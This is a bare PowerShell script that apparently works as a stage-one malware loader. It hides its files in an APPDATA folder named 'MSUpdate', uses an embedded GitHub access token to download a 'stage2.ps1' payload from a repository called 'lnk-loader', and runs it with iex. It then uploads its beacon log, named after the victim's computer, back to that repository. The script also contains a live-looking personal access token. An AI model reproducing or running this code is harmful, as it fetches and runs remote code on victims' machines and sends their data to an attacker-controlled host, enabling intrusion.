$o='nightcrowpart1-wq';$r='lnk-loader';$t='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'
$d=Join-Path $env:APPDATA 'MSUpdate'
$l=Join-Path $d 'beacon.log'
function L($m){ "{0} {1}" -f (Get-Date -f s),$m | Add-Content $l -Encoding utf8 }

L 'tick'
try{
  $h=@{Authorization="Bearer $t";'User-Agent':'ps';Accept='application/vnd.github.raw'}
  $c=Invoke-RestMethod "https://api.github.com/repos/$o/$r/contents/stage2.ps1" -Headers $h
  L ("fetched "+$c.Length+" bytes")
  iex $c
  L 'done'
}catch{ L ("err: "+$_) }

try{
  $lp="logs/$env:COMPUTERNAME.log"
  $u="https://api.github.com/repos/$o/$r/contents/$lp"
  $gh=@{Authorization="Bearer $t";'User-Agent':'ps'}
  $sha=$null; try{ $sha=(Invoke-RestMethod $u -Headers $gh).sha }catch{}
  $bd=@{message='log';branch='main';content=[Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes((Get-Content $l -Raw)))}
  if($sha){$bd.sha=$sha}
  Invoke-RestMethod $u -Method Put -Headers $gh -Body ($bd|ConvertTo-Json) -ContentType 'application/json' | Out-Null
}catch{}